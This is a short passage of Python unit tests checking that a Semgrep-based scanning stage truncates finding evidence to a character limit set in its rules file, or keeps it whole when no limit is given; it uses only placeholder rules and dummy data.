    def _stage(self, tmp_path: Path, limit: int | None) -> SemgrepStage:
        document: dict = {"rules": [{"id": "x", "pattern": "x", "languages": ["python"]}]}
        if limit is not None:
            document["settings"] = {"evidence": {"max_chars": limit}}
        rules_path = tmp_path / "rules.yaml"
        rules_path.write_text(yaml.safe_dump(document))
        return SemgrepStage(rules_path=rules_path)

    def _finding(self, stage: SemgrepStage) -> Finding:
        result = {
            "check_id": "test.rule",
            "path": "/tmp/x/payload.py",
            "start": {"line": 3},
            "extra": {
                "lines": "0123456789ABCDEFGHIJ",
                "message": "m",
                "metadata": {"category": "C", "confidence": "0.9"},
            },
        }
        return stage._result_to_finding(result, Path("/tmp/x"))

    def test_limit_comes_from_rules_file(self, tmp_path: Path) -> None:
        finding = self._finding(self._stage(tmp_path, 8))
        assert finding.evidence == "01234567"

    def test_default_limit_when_settings_absent(self, tmp_path: Path) -> None:
        finding = self._finding(self._stage(tmp_path, None))
        assert finding.evidence == "0123456789ABCDEFGHIJ"
